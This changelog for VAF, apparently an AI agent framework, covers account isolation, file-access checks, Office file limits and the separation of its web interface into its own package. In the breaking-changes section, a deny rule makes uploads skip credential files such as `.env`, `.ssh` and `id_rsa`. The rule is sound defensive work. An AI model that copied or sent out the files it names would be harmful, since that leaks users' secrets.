- Settings that hold for everybody, such as the memory, the length of answers or which links open by
  themselves, can only be changed by an administrator. Reading answers aloud is each person's own
  choice; until somebody chooses, the setting from before the update applies. The Settings page
  shows an ordinary account only what it can change. Restart a running VAF.
- Only an administrator can now install or remove the languages of the local voice service, start the
  training of a tool, read the source of a custom tool, decide whether and under which name VAF adds
  itself to the commits it makes, and stop the sound of the computer VAF runs on. Everybody still
  stops what plays in their own browser.
- Tag links on the Memory page belong to each person: a link changes only the memories of whoever
  made it. Links from before the update stay with the owner of the machine; everybody else starts without any.
  A linked tag has at most 128 characters and an account at most 500 links.
- A connection to `/ws` whose token names no account is closed instead of counting as the machine
  owner's.
- The check of commands that delete folders compares the folder a path names. It now also protects
  whole drives and, on a Mac, `/Library`, `/Applications` and the drives under `/Volumes`. Single
  apps and folders inside a project can be deleted as before when the path is written out; a
  variable right after one of these folders is refused. For a folder of your own named like
  `~name`, write `./~name`. Restart a running VAF.
- Attachments to Telegram, Discord, WhatsApp, the Veyllo App and e-mail, the files an automation
  delivers and files saved to cloud storage are held to the account's own data.
- Word, PowerPoint and OpenDocument files now have limits on what is inside them, as Excel
  workbooks already had: at most 256 MB unpacked and 10,000 parts, and for Word and PowerPoint at
  most 4,000,000 elements, attributes and texts and 100,000 links. Excel workbooks have the limit
  of 10,000 parts too. A file over a limit is refused with a message that says which; ordinary
  large documents open as before. A password-protected Word or PowerPoint file and one in the
  format before 2007 now say so, and what helps. An Office file attached to a chat that cannot be
  opened shows the reason instead of a preview.
- An image in a chat is checked against what the account may read each time it is read.
- Files opened, downloaded or saved in the web UI, the picture the image viewer describes and
  a research report opened in the Document Viewer are held to the account's own data. A report
  whose chat was deleted while it was written is not shown. The image viewer describes pictures
  up to 25 MB. A file in a folder that you may enter but not list is not found there; give the
  folder read permission to open it.
- A document is checked against what the account may read each time the learning run reads it.
- An account's own folder and a room's shared folder below `VAF_Projects` count only where they
  really lie: a link in the place of such a folder gives access to nothing. This affects you only
  if you keep the folder of a single account, chat or room in another place through a link. Move
  `VAF_Projects` or the whole Documents folder instead; those may be links. Administrators still
  reach their files, but the workspace window and the list of all workspaces refuse uploads, new
  folders, new names and deletions behind such a link, and a room whose folder is behind one has
  no shared folder for them either.
- The workspace window, the list of all workspaces and a room's shared folder check a folder once
  and keep to that one when they list, open, upload and delete files. Deleting a link to
  something in the same workspace removes the link and leaves what it leads to.
- Deleting a room now says so when its shared folder could not be removed completely, for example
  because the folder is a link. An interface of your own can read the new error code
  `room_files_left` (wire contract `72f2b6d9760f`).
- `read_file`, the librarian, the document viewer, mail attachments and single-file uploads over
  SSH and FTP open the file they checked. A file that changed in that moment is refused, and the
  answer says to try again. They also refuse a file in a folder that you may enter but not list;
  give the folder read permission to open it.
- `write_file` and `edit_file` save into the folder they checked. If it is replaced in that moment,
  nothing is saved and the answer says so. They need read permission for the folder too. Restart a
  running VAF.
- Moving and renaming files keeps to the same limits as reading and writing them: an account
  without administrator rights moves files only within its own folder and the shared folders of
  its rooms.
- An automation keeps to the files of its account. The report of any account but the machine
  owner's is saved in `Documents` in that account's own folder, or in the folder of its own that
  the task names, and only files the account may read are attached. A report that would have gone
  elsewhere is saved in the account's own folder, and the result says where. For the machine
  owner the folders stay the same, with one difference: a missing folder whose name only contains
  a word like `documents` is now made as named.
- On an installation with several accounts, each account now gets only its own unread marks, its own
  list of tools, its own context figures and the output of its own workflows. Only an administrator
  can change the list of trusted sources, and what two administrators change at the same moment is
  both kept.
- **User names that work on every system.** A new user name has 2 to 50 characters with at least one
  letter or digit. It can no longer contain characters that file names do not allow or invisible
  characters, or be a name Windows reserves. It must differ from every other account's, and from a
  deleted one's whose data is kept, in more than dots, spaces or other signs (`al.ice`, `alice`).
  Existing accounts keep their names. The refusal is shown in your language. If two existing names
  differ only in capitals, type yours exactly; `vaf users` names both when it cannot tell them apart.
  An application built on VAF asks the same rules with `vaf.check_account_name` (`docs/EMBEDDING.md`).
- **Check Inbound if two account names look alike.** Every account now has its own Inbound (Front
  Office) instructions, contacts and mail chats, whatever its name looks like. If two user names
  differ only in dots, spaces or other signs (`al.ice`, `alice`), ask both people to sign in and look
  at Settings, Connections, Inbound and at their contacts themselves. What was saved under the shared
  name (`alice`) stays with the account that is called exactly that. The other one, or both if each
  name has such a sign (`al.ice`, `al ice`), has to enter its instructions and contacts again; until
  then its agent answers without them. Who was blocked there stays blocked for each account, until
  that account allows them.
- Two changes to one account at the same moment no longer lock that account. If two administrators
  reset the same password at once, the second is told to try again. The last administrator cannot be
  removed, also when two do it at once.
- A new account no longer finds what a deleted account of the same name left: identity, assistant
  instructions, front office briefing, contacts, connections, and messenger and mail chats. The
  registered numbers, stored passwords and keys are removed when the account is deleted; its data
  is kept unless you choose otherwise, and now also the files of its messages that were still waiting to be sent.
  Folders from earlier deletions are set aside when the name is used again.
  The deleted account's own name can be used again. While a file of stored passwords or the list of deleted
  accounts cannot be read, no account can be created; the message names the file and what to do.
  The same holds for one name while the computer's keyring does not answer and may still hold
  passwords of an earlier account with it. An old connection whose keyring is gone for good can be
  removed on the page.
  A sign-in at a mail, cloud, GitHub or tool server that comes back after its account was deleted
  or switched off is refused, and nothing of it is kept when that happens while VAF gets the tokens.
  `DELETE /api/users/{id}` now also answers `data`, `left` (what could not be ended yet) and
  `kept_id`. When the end of the account cannot be written down, nothing is deleted and the answer
  carries `code`. An application built on VAF does the same with `vaf.begin_account_end`; see "When
  an account is deleted" in `docs/EMBEDDING.md`. Restart a running VAF.

## [0.1.0a39] - 2026-12-29

**Milestone: the framework and its web interface are separate parts.** VAF's web interface is now a
folder of plain files that reaches the agent only through VAF's HTTP API and one WebSocket. In the
code the web server and the desktop window are a package of their own, `vaf.harness`, which the
framework does not import. So you can put an interface of your own on VAF:
`vaf server ui set <folder>` serves it at VAF's address and behind VAF's sign-in,
`docs/BUILD_YOUR_OWN_UI.md` describes every message a chat page needs, and `examples/own_web_ui` is
a working one in three files. The WebSocket protocol carries a version number, the API is recorded
in the repository, and every change to it is listed here. The terminal is another client of it:
`vaf run` opens the chats of the VAF that is already running.

### Breaking changes

Each entry says who is affected and what to do.

For everybody who runs VAF:

- **Port 3000 and the separate Node.js web server are gone.** VAF serves its web interface itself.
  Affected: a bookmark, a script or a reverse proxy of your own that names port 3000, and whoever
  set `VAF_WEB_UI_PORT`, which has no effect any more. Open `http://localhost:8001` instead, or
  `http://localhost:8005` while HTTPS is on, and send every path of a reverse proxy there
  (`docs/setup/NGINX_REVERSE_PROXY.md`). A firewall rule of your own for port 3000 can go. The
  address for other devices (`https://<LAN-IP>:8443`) stays. Set your theme and language again:
  they fall back to the defaults once, because the page moved to a new address, and in the
  desktop window once more when you first switch Local Network on or off.
- **WhatsApp needs Node.js 20 or newer.** Affected: whoever installed Node.js 18 themselves.
  Until then WhatsApp stays off, and **Start WhatsApp** says why. Install a current Node.js and
  start WhatsApp again; you do not need to link your number again.
  The Node.js that VAF's installer brings is new enough.
- **`vaf run` chats with the VAF that is already running** instead of starting a second agent: esc
  stops a reply, a reply goes on after you quit, and the browser shows the chat at once. Affected:
  whoever wants the agent in the terminal itself, and whoever switches the engine or the local
  model file or uses `/context` or `/restore` there, which an attached terminal cannot do. Use
  `vaf run --local`. When no VAF runs, `vaf run` runs an agent of its own as before; when the
  running one cannot be reached, it does so too and says why. Scripts and pipes, `--classic` and
  the `tui_mode` values `modern` and `classic` work as before.
- **`vaf run --web` leaves VAF running when you quit.** It uses the VAF service instead of a server
  of its own in the terminal: it starts VAF when it does not run, shows the address of the web
  interface and opens the chat, and messengers, mail, timers and every account are served then, as
  with `vaf start`. Affected: whoever ended VAF by ending that terminal; run `vaf stop`. In a
  script it prints the address and ends. `--web` is refused together with `--classic` or
  `--local`, or with a message in a script (use `vaf prompt`), and `web_ui_enabled` no longer
  affects it. Quit a `vaf run --web` left open from before this update: it still runs its own web
  server on port 8001, and VAF's web interface cannot open until it is gone.
- **The agent's working memory (goal, plan, tasks, notes) lies in `~/.vaf/main`** and no longer in
  `.vaf/main` of the folder you start VAF in. Affected: whoever started VAF in another folder than
  the home folder, and automations and other agents without a chat everywhere. Their plans, tasks
  and notes start empty once; the chats are untouched. To keep them, stop VAF and copy `sessions`
  and `conversations` from that folder's `.vaf/main` to `~/.vaf/main`; for an agent without a chat,
  `docs/DEBUGGING.md` says how to find its new folder.
- **Local MCP servers start in a folder of VAF's own,** `mcp` in its data folder. Affected: a
  server whose command names a relative path; write the full path, VAF tells you when such a
  server does not start. A server whose option names a file without its folder, such as
  `--db-path data.db` or Docker's `-v ./data:/data`, starts with new, empty data there, which the
  agent's file tools do not read: name the full path of the old data. On Windows a command that
  runs a `.cmd` or `.bat` file may not hold characters the command prompt acts on, such as `&`
  or `%`.
- **`XDG_DATA_HOME`, `XDG_CONFIG_HOME` and `XDG_CACHE_HOME` count only as full paths** (on Windows
  `LOCALAPPDATA` and `APPDATA`). Affected: whoever set one of them to an empty or relative value.
  VAF treats it as not set and uses its folder in your home; the log of the start names the
  variable. Set it to the full path of the folder VAF used until now.
- **`PATH` and `PYTHONPATH` count only with full paths.** Affected: whoever has relative or empty
  entries in them; name absolute folders. On Windows, commands the agent runs that call a script
  of the current folder by its bare name are affected too: call it with its folder,
  `.\build.bat` or `.\gradlew build`.
- **A launcher of your own for VAF should call `run_vaf.sh`** (`run_vaf.bat` on Windows). Affected:
  whoever starts VAF with a script of their own that runs Python directly.
- **VAF starts its Docker services only with the compose file of its own installation.** Affected:
  whoever installed VAF with pip and starts it inside VAF's own source checkout. Install it from
  there with `pip install -e .` to keep the automatic start.
- **A `VAF.md` that is a link out of its project is skipped,** and the terminal says so once.
  Affected: projects that share one `VAF.md` that way. Replace the link with a real file.
- **An automation saves its output file only into an ordinary folder.** Affected: automations whose
  output folder is a hidden or settings folder of your home folder, a folder of VAF's own, or the
  web interface you set. Such a run fails and says so. Choose an ordinary folder, such as
  Documents.
- **An account's folder and a chat's folder have to be ordinary folders.** Affected: whoever
  replaced one of them below `VAF_Projects`, or a folder VAF makes in it, with a link. VAF saves
  nothing there. Make it an ordinary folder again; `VAF_Projects` itself may be a link.
- **A folder the agent uploads or copies leaves out what its file tools do not open.** That is
  every entry named `.env`, `node_modules`, `.git`, `.ssh` or `id_rsa`, and VAF's own data, and
  the answer says how many entries were left out. Affected: whoever lets the agent upload a folder
  over SSH or FTP, run a project's tests or copy a folder into a sandbox environment, and needs
  such a file there. Put a `.env` on the server yourself and install the packages there; let a
  test make the settings it needs. A single `.env` was never uploaded and still is not: the answer
  is "Access denied: .env". Files with a longer name, such as `.env.production`, go along as
  before.
- **`VAF_IN_AUTOMATION` is no longer set and no longer read.** `VAF_BACKGROUND_RUN=automation`
  takes its place. Affected: a script of your own that an automation runs and that reads the old
  variable; read the new one. And whoever set the old one to `1` themselves. For a `vaf prompt`, set
  the new one: it uses the better model of DeepSeek Auto, sends no live updates and starts no
  workflow by itself, as before. For a program with an agent of its own, build a `vaf.CoreAgent`
  with `run_kind="automation"` (`docs/EMBEDDING.md`), or set the new one for an agent built without
  a `run_kind`. Without either, that agent may ask questions, and its prompt counts as your answer
  to an open one. A `vaf prompt` or a program of your own that a command of an automation starts
  gets the new variable by itself.

For programs of your own that talk to VAF's server:

- **`GET /` is the web interface** and no longer answers `{"status": "VAF Backend Online"}`.
  Affected: a script or a monitor that reads that answer. Ask `GET /api/health`, or for the
  version `GET /api/version`, which needs a sign-in from another device
  (wire contract `3e382ea01f7a`).
- **A page on port 3000 is no longer trusted with your session.** Affected: developers who run the
  interface's development server, or a page of their own there. Start VAF with that server's
  address in `VAF_WEB_UI_DEV_ORIGIN`, such as `http://localhost:3000`.
- **The interface's development server finds VAF by `VAF_DEV_BACKEND`.** `VAF_API_HOST`,
  `VAF_API_PORT`, `VAF_INTERNAL_API_PORT` and `VAF_TLS_ENABLED` are no longer read there. Affected:
  developers who run `npm run dev` in `web/` against a VAF with HTTPS on or on another port. Set
  `VAF_DEV_BACKEND=http://127.0.0.1:8005` while HTTPS is on, or your VAF's address; without it,
  `http://127.0.0.1:8001` is used.
- **The interface's development server answers this machine only.** `npm run dev` in `web/` listens
  on 127.0.0.1 instead of every address. Affected: developers who opened it from another device,
  such as a tablet. Build the interface (`npm run build`) and open VAF itself from there, at
  `https://<LAN-IP>:8443` with Local Network on.
- **An unknown or malformed WebSocket message is answered with an `error`** instead of being
  ignored. Affected: a client that sends types VAF does not know, or that takes every `error` for
  the end of a reply. Send only the types in `docs/web-ui/WEBUI_WEBSOCKET_FLOW.md` and decide by
  the `code` of the error.
- **`POST /api/whatsapp/start` answers an admin with 500 when no account could be started,** with
  the reasons in `detail`, one line per account; it answered 200 before. Affected: an interface
  that takes every answer for a start. Check the status code. `POST /api/whatsapp/restart` answers
  the same way. When other accounts run, both answer 200 with the reasons in `message`, and
  `/restart` also lists the names in the new field `refused`.

For applications built on VAF's library:

- **Six modules are no longer in `vaf.core`.** `web_server`, `web_interface`, `live_view`,
  `desktop_window` and `display_platform` moved to `vaf.harness`, and `frontend_manager` is gone
  with the Node.js server. Affected: code that imports one of them; none was ever public API, and
  no alias is left behind. Import from `vaf`, as `docs/EMBEDDING.md` describes: `vaf.harness` is
  VAF's product layer, not framework surface.
- **`Agent(session=...)` refuses a chat without an owner for any account but the machine owner's.**
  Affected: an application that passes a `user_scope` and still has chats saved without one. Open
  those with the machine owner's scope, or without a `user_scope`, and give the account a chat of
  its own with `Agent.new_session`.
- **A gated tool nobody can confirm is refused.** With `VAF_NONINTERACTIVE=0`, no confirmation
  responder and no saved conversation, VAF used to ask on the terminal. Affected: applications
  that relied on that question. Register a responder (`agent.set_confirmation_responder(fn)`, see
  docs/EMBEDDING.md).
- **VAF prints nothing on your application's stdout.** Building an agent no longer loads VAF's
  terminal printer. Affected: applications that read or show the coder's progress from stdout.
  Take the `coder_output` events of `vaf.add_event_listener` instead (`vaf.UI_EVENT_TYPES` names
  every event).
- **A tool no longer receives an account, a name, a role or a chat it did not ask for.** Affected:
  tools of your own that read such a value from their arguments. Declare it in `identity_kwargs`,
  and the tool gets the caller's own; a value the model writes counts only for a parameter the
  tool lists itself. The keys the chat lane hands built-in tools (`_agent`, `_session_id`,
  `_session_workspace`, `hold`, `hold_session`) are removed from the model's arguments as well.
- **An exception raised by `on_token` ends the turn and comes out of `run()` unchanged** instead of
  being taken for a provider failure. Affected: applications whose callback can raise. Catch it in
  the callback, or around `run()` when the turn is meant to end there.

### Added

- Build your own web interface for VAF: one page, `docs/BUILD_YOUR_OWN_UI.md`, with everything a
  chat page needs, and a working example without a build step in `examples/own_web_ui`. Install
  the example with `vaf server ui set examples/own_web_ui` and go back with `vaf server ui reset`.
- `vaf server ui try <folder>` runs your web interface on a VAF without a model, so you can build and
  test it before anything is set up. It needs `vaf[server]` and no key, no Docker and no running VAF,
  and opens at `http://127.0.0.1:8010`. It prints its accounts and the words that get you a tool, a
  question, a file, a long answer you can stop, or a failure, and it can break the connection for
  you. It is VAF's real server with a script for the model. It answers what
  `docs/BUILD_YOUR_OWN_UI.md` describes, works in a throwaway folder and keeps nothing.
- `vaf.work_folder` and `vaf.current_work_folder`: one process can run agents in several project
  folders. Inside `with vaf.work_folder(path):` relative paths, commands, the coder, the
  project's `VAF.md` and the folder a confirmation trusts are the project's, whatever folder the
  process runs in, and a tool of your own asks `vaf.current_work_folder()`. docs/EMBEDDING.md
  has a new section, "One process, several project folders".
- The PyPI package carries VAF's web interface, already built: after
  `pip install --pre "vaf[server]"` VAF serves it on its own address with no Node.js on the
  machine. `vaf server ui show` says when an installation carries none. Installs from a
  source checkout still build their own on the first start. The package includes the
  licence notices of the npm packages in it, in `vaf/web_ui/THIRD_PARTY_NOTICES.txt`.
- `VAF_NO_LOCAL_INFERENCE=1` in the environment keeps a process and the processes it
  starts from downloading or starting a local chat, voice-call or speech model, whatever the
  configuration says. For a test run or a CI job: an agent that ends up on the local model
  there downloads nothing, its `run()` returns an empty text and `last_turn.failed` is True.
  The refusal and `vaf profile` name the variable when it is the reason. It only narrows; it
  never gives local models back to an installation without them.
- Applications built on VAF can run their agent without a model: `vaf.ScriptedBackend`
  answers from a script you write (text replies, tool calls, failures) when passed as
  `Agent(backend=...)`. The model's requests then need no key, reach no network and count
  nothing toward your spend, and a scripted agent never falls over to a real provider; the
  tools it calls, and lanes that build their own model backend (image description,
  sub-agents in a process of their own), still work as configured. Examples 01, 02, 04,
  05 and 06 take `--offline`, and the new `examples/14_own_ui.py` shows an interface of your
  own (streamed text, tool cards, confirmations, a chat list with switching, and Stop)
  running offline. docs/EMBEDDING.md has a new section, "Build your own UI". With
  `ScriptedBackend(..., pace=0.04)` the text grows on the screen as a real model's does, so
  streaming and Stop can be tried too.
- The voice turn runs without a model too: `VoiceTurnEngine(backend=vaf.ScriptedBackend([...]))`
  answers the reply layer from your script, with no key, no network and nothing booked as
  spend for it, so a car assistant or a home speaker built on VAF can be tested offline.
  Speech-to-text keeps its configured lane unless you inject `transcribe` (example 09
  does); speaker ID scores locally whenever a voice profile is enrolled for the call's
  scope.
  `examples/09_voice_turn.py` takes `--offline`, and example 03 now runs in VAF's own test
  suite against a scripted model, while the `vaf` command itself keeps no offline switch.
- Applications built on VAF can show what the agent is doing in their own interface:
  `vaf.add_event_listener` (or `add_event_listener` on one agent) delivers every event of a
  turn, including the tool cards and the context gauge, each stamped with the chat, the
  account, the turn and the step it belongs to. VAF's web interface now receives its tool
  cards and context updates through the same listener; what it shows is unchanged.
- Applications built on VAF can announce the files and documents their own tools create with
  `vaf.announce_file` and `vaf.announce_document`; every event listener hears them as
  `file_created` and `document_ready`, stamped with the chat, the turn and the step. VAF's web
  interface now receives its file chips and opened documents through the same listener; what
  it shows is unchanged.
- Applications built on VAF hear when a person's inbox, room list, calendar or Veyllo App
  room changes, plus their notifications, retrieved memory snippets, memory learning, unread
  marks and held drafts, as events on the same listener as files and tool cards. A tool or
  route of your own can tell a person's screens to refresh with `vaf.announce_change`. VAF's
  web interface now receives all of these through that listener; what it shows is unchanged.
- Applications built on VAF hear the live views of VAF's sub-agents and browser (the coding
  agent's project and code, research and document progress, the librarian, learning
  progress, browser screenshots and steps) on the same event listener as files and tool
  cards, and `vaf.announce_file` now records the file on its chat, so it is still there
  after a reload.
- An event listener now hears when the agent takes back a reply it streamed before retrying
  it (`clear_last_assistant`, with the round to drop). In VAF's server it also hears every
  chat turn's text, its end, the context figures and the local model's state. VAF's web
  interface and the Veyllo App now receive the chat turn through that listener; what the web
  interface shows is unchanged.
- In VAF's server an event listener now also hears the Sub-Agent window, each sub-agent
  result VAF delivers to a chat (`subagent_output`) and the summary VAF writes into the chat
  when a sub-agent finishes. VAF's web interface receives them through that listener; what
  it shows is unchanged apart from the hidden password below.
- An event listener now also hears the Workflow Runtime panel (a run's start, its steps, its
  output lines and its end, and a saved workflow), the document panel (an attached document,
  an edit in the Document Editor, the learning cursor) and a sub-agent's output lines. VAF's
  web interface receives them through that listener, in the order they were sent.
- An event listener now also hears a turn typed in VAF's terminal (`vaf run`, the terminal
  app): its state (the new `status_update`, `thinking` or `idle`), its text, its end and the
  context figures. It also hears an automation's result and a background thinking pass's
  question or reminder, each as a message of its own for the chat it was saved in. VAF's web
  interface receives all of them through that listener.
- VAF's server API (the HTTP routes and the WebSocket messages the web interface uses) is
  now recorded in the repository and checked by the tests. From now on every change to it is
  listed here, so an app that talks to VAF's server can see when it changed
  (wire contract `72558ccb0b2b`).
- VAF's web server now states the version of its WebSocket protocol (`protocolVersion` in the
  first message, version 1) and lists every message type in one table and one document. Every `error`
  message carries a stable `code` beside its text, and the web interface gets the type lists
  as generated TypeScript; it looks and behaves the same. For your own Python UI,
  `vaf.UI_EVENT_TYPES` names every event VAF publishes for a screen
  (wire contract `7a8a81ad5588`).
- Your own app can now answer "allow this tool?": `Agent.set_confirmation_responder` on the
  library, plus `vaf.wait_for_confirmation`, `vaf.add_confirmation_listener`,
  `vaf.answer_confirmation` and `vaf.pending_confirmation` for a UI that answers later. VAF's
  web UI and terminal app now use the same functions.
- Applications built on VAF can show a list of chats and move one agent between them:
  `vaf.list_sessions` lists an account's conversations, `Agent.load_session_context` switches
  to one with the same ownership check as `Agent(session=...)`, `Agent.new_session` starts a
  stored chat and `Agent.session_id` names the current one. The thread declarations
  `vaf.set_current_session_id`, `vaf.session_context`, `vaf.set_current_turn_id` and
  `vaf.get_current_turn_id` are public, and `Agent.run` declares its own chat on the thread it
  runs on.
- Applications built on VAF see VAF's model downloads on the event stream
  (`model_download_progress`, `model_download_done`), the same frames VAF's own download
  banner shows. Running an agent from your own code no longer pulls in VAF's web interface.
- `vaf server ui show|set|reset`: VAF serves a web interface you built yourself (a folder with
  an `index.html`) on its own address and with its own sign-in, instead of its own. A running
  VAF picks the change up at the next page load. Every file in that folder is served to every
  device VAF admits, so `set` refuses your home folder, VAF's own folders and anything that
  contains them.
- `vaf run --attach`, or just `vaf run`, opens the terminal app as a client of the VAF service
  that is already running: the service runs the agent, and the terminal shows the chat, its
  tools and the confirmations without loading a second agent or model. It signs in with a token
  of its own that lives 12 hours, works only on this machine, is listed as "Terminal app" under
  Settings, Account, and ends when the terminal quits or its window closes. Settings writes the
  configuration file the service shares; a setting the running service already loaded applies
  when the service restarts. The engine switch and a few commands are not available in this mode
  yet and say so.
- The terminal app attached to the VAF service (`vaf run --attach`) can stop the reply being
  written: press `esc` or type `/interrupt`. As with Stop in the web interface, sub-agents keep
  running and messages still waiting behind the reply are dropped too. A terminal that runs its
  own agent says that a reply there cannot be stopped yet. When the service refuses a request
  from the attached app, the app now names the request it refused instead of guessing which one it was.
- On a narrow terminal the top bar of `vaf run` keeps its state word (such as ready or
  working) in view: the model name and the microphone mark give way first, then a long chat
  name is cut.
- While the web interface waits to reload for a newer VAF because you are still typing,
  editing or waiting for a reply, a quiet line above the message box says that a newer
  version is ready.

### Changed

- **`vaf update` checks your Python first.** When the new version does not support the Python your
  VAF runs on, the update is refused before anything happens: VAF keeps running, and the message,
  also in the web interface, names your Python, the versions that work and the commands to type.
  Until now VAF was stopped, the update failed and went back without saying what to do.
  `vaf update --dry-run` shows it too. This works for updates that start from this version on. If you
  run 0.1.0a38 or older on Python 3.14, do this once in the VAF folder: `vaf stop`, then
  `./install.sh` (it replaces the Python environment; `./install.sh --server` on a server), then
  `vaf update`. On Windows: `.\run_vaf.bat stop`, `.\install.bat`, `.\run_vaf.bat update`.
- After an update that the updater refused, the web interface lets you start another update, a repair
  or a backup without restarting VAF.
- Running `install.sh` again after getting newer files no longer leaves the web interface of the
  version before in place. VAF builds it anew at the next start.
- WhatsApp runs on Baileys 7. Your linked number stays linked: restart VAF and it reconnects.
  Contacts whose number WhatsApp hides behind an ID are recognized more reliably. Before the first
  start VAF keeps a copy of the login and deletes it once WhatsApp is connected. To return to an
  older VAF after that, link the number again. If WhatsApp asks for a new code after the update,
  use **Re-link (new QR code)** in the WhatsApp settings; your contacts and chats stay.
- With several accounts, what WhatsApp tells one account about the number behind a chat's ID stays
  with that account. Only what an admin's own WhatsApp learns, and an admin's **Assign number**,
  counts for everybody.
- When you answer a WhatsApp chat from the agent's phone, only your own account's agent pauses there
  for ten minutes, not the agent of another account with the same contact.
- **Restart WhatsApp** tells an admin which accounts did not start, and why. **Start WhatsApp**
  tells an admin why their own did not. What the two routes answer is under "Breaking changes".
- **`vaf tray` now opens the window of a VAF that is already running without one**, for example after
  `vaf start` or `vaf run --web`. Nothing restarts, and a reply being written goes on. If VAF has a
  window, it comes to the front. When no window can open, `vaf tray` says why and names the address
  of the web interface. Starting VAF from its icon while it runs no longer opens the browser next
  to the window, only when there is no window. A VAF that was running before this update needs one
  restart first, which ends replies being written.
- When another program, or a VAF of another account of the computer, holds VAF's port 8002, a start
  from the icon no longer says that VAF is already running and opens the browser. It says that the
  port is taken.
- What the agent says before it uses a tool is now shown in full before the tool starts. A
  permission question no longer appears below half a sentence.
- A web interface of your own (`vaf server ui set`) no longer needs a sign-in page: VAF shows its
  own, second factor and first-run setup included, and sends the browser back to your interface.
  A folder with a `login.html` keeps its own. A page of your folder is now shown only after
  sign-in. `vaf server ui show` says whose sign-in page is used.
- For whoever builds a web interface on VAF: the fields of every message a chat page sends or
  receives, each with its value type, are now declared and recorded with the rest of the server
  API, so a removed or changed one is listed here as a breaking change. No message changes
  (wire contract `571ec5f7c852`).
- For whoever builds a web interface or a program on VAF's server: `protocolVersion` now also covers
  the HTTP requests `docs/BUILD_YOUR_OWN_UI.md` names (sign-in, first setup, files, version). A
  change that breaks a client of theirs raises the number. `GET /api/version` and
  `GET /api/auth/needs-setup` answer it too, so a program and a sign-in page of your own can check it
  before they connect. Every other route under `/api` belongs to VAF's own interface and may change
  with a line here (wire contract `31f089aa4c5e`).
- The connection of a web interface now sends the open permission question of the chat it opens
  right after connecting, so a page that is loaded again while the agent waits for an answer
  shows the question at once.
- A terminal attached to the running VAF (`vaf run`):
  - After `vaf restart`, `vaf update` or a lost connection the attached terminal connects again by
    itself, in the same chat. What you type meanwhile stays in the input box; a message that was
    cut off is named, and VAF does not send it again by itself. A terminal that has been open for
    more than 12 hours does not connect again: type `restart` in it, which asks for the password
    and opens the same chat.
  - A confirmation in the attached terminal belongs to its chat: when you open another chat, the
    question closes and comes back with the chat it was asked in.
  - The attached terminal switches the provider, the model and API keys, and the running service
    uses them from the next message on. It asks before a switch to the local model starts a
    download. The context limit, server persistence and the input language also take effect there
    at once.
  - The attached terminal works in the folder it was started in, like a terminal with its own
    agent: relative paths, commands, the coder and the project's `VAF.md`. The confirmation, in
    the terminal and in the browser, names the folder that "always" trusts. A timer or a
    sub-agent's summary has no such folder. Restart VAF once after the update.
- The coder now works in the folder you start VAF in whenever it can write there, also without
  git or another project file, and no longer picks a project folder it cannot write to. When
  you ask for a new website or project, in English or German, it makes a folder of its own.
  A folder without a project file is no longer shown to the agent as part of a project.
- The page check (`render_check`) now lists the requests a page sends to another server
  (a web font, a CDN script, an embed), so the coder notices when a site it wrote would
  contact a third party, and the coder is now told to load nothing from other servers
  unless the task asks for it. In the addresses the check reports, passwords and values
  named as a token, secret or API key are hidden (other signed parameters, such as a
  signature or a bare `key=`, are not). A long report is shortened list by list, so the
  page's text is not cut off.
- When the server refuses a change in the tool, skill, workflow or MCP editors, the trusted
  sources, a model download, an automation or speech input, the reason is said in the
  interface language, with the server's detail where it adds something. The skill editor
  offers the security override only when the security scan blocked the skill.
- The web UI's live windows for the coding, research, document, librarian and browser agents,
  and the document learning banner, now take their field lists from one declaration in the
  framework. The /ws snapshot and the generated `web/lib/wsProtocol.ts` carry those fields, and
  the web build fails when the page does not pass on a declared field, so such a field can no
  longer go missing silently; a field an agent sends without declaring it fails the test suite.
  Nothing visible changes (wire contract `2db31bd763ea`).
- The confirmation dialog, the speaker question, the model download and maintenance banners
  and the browser agent's live screenshot and step lines in the web UI now take their field
  lists from one declaration in VAF too. The /ws snapshot and the generated
  `web/lib/wsProtocol.ts` carry them (its field list is now `PAYLOAD_FIELDS`, with
  `PayloadType` and `PayloadField`; `DeclaredView` keeps its name), and the test suite fails
  when the page does not pass on a field VAF sends, so such a field can no longer go missing
  silently. Nothing visible changes (wire contract `7dd35311ce6a`).
- The Sub-Agent window's status lines, the model download's end and the Workflow Runtime
  panel's frames in the web UI now take their field lists from the same declaration in VAF,
  and the test suite fails when the page does not pass on a field VAF sends or reads one VAF
  never sends. Nothing visible changes (wire contract `672733adaf7a`).
- Nothing visible changes. Behind the scenes, the web UI's waiting places (a chat message in
  line, a dictation, a live call and a document preview) and a chat's history, including the
  place it carries for a queued message, now take their field lists from one declaration in
  VAF. The /ws snapshot also records the fields of that nested place, and the test suite
  fails when the page does not pass on a field VAF sends or reads one VAF never sends
  (wire contract `acc02c15497e`).
- The web UI now types every message it receives over its connection to VAF from the generated
  wire contract, checked when the web UI is built. For a message type with declared payload
  fields, reading a field VAF does not send or a key a declared nested object does not have
  fails the web build; other registered message types stay open to any read. Handling a
  message type VAF never sends fails the build for every type. The generated
  `web/lib/wsProtocol.ts` also carries the routing stamps (`ROUTING_KEYS`, recorded in the /ws
  snapshot as `routing_keys`) and the declared nested objects for your own UI. Nothing visible
  changes (wire contract `df757582068a`).
- A chat's history as the web UI receives it (each message, its images and its files) now
  takes its fields from one declaration in VAF: the web build fails when the page reads a field
  a history message does not have, the test suite fails when it drops one VAF sends, and the
  generated `web/lib/wsProtocol.ts` carries the message, image and file shapes for your own UI
  (`ShapeObject<'history_message'>`, and `SHAPE_NESTED` for the lists inside a message). The
  /ws snapshot records them, and a nested field that turns from one object into a list, or back,
  counts as a breaking change there. Nothing visible changes (wire contract `80b258c4a224`).
- The hand-driven browser window's lease messages now take their field list from the same
  declaration in VAF, and one builder makes every one of them, so the test suite fails when the
  web UI does not pass on a field VAF sends. The /ws snapshot and the generated
  `web/lib/wsProtocol.ts` carry the six fields of `browser_interactive_state`. Nothing visible
  changes (wire contract `900d1ce7212a`).
- The web UI's agent rooms, the Veyllo App room, a room's invite list, an agent's invitation
  and a room's task record now take their field lists from one declaration in VAF, down to
  each member, message, task, vote and invitation. The web build fails when the page's room
  types and VAF's fields differ, and the generated `web/lib/wsProtocol.ts` carries the room
  shapes for your own UI, with `DeclaredShape` for a state that keeps one of them whole.
  Nothing visible changes (wire contract `1e560097daa6`).
- The web UI now knows the type of every value VAF declares in the messages it receives over
  its connection to VAF: using a declared number as text fails the web build, and so does
  comparing a Workflow Runtime step's status (`workflow_update.status`, the one status declared
  as its four values) with a value VAF never sends. The generated `web/lib/wsProtocol.ts` carries these value types for your own
  UI (`PayloadValueTypes` and `ShapeValueTypes`), the /ws snapshot records them, and a removed
  or changed one is reported as a break. Nothing visible changes
  (wire contract `d54ebb391a5a`).
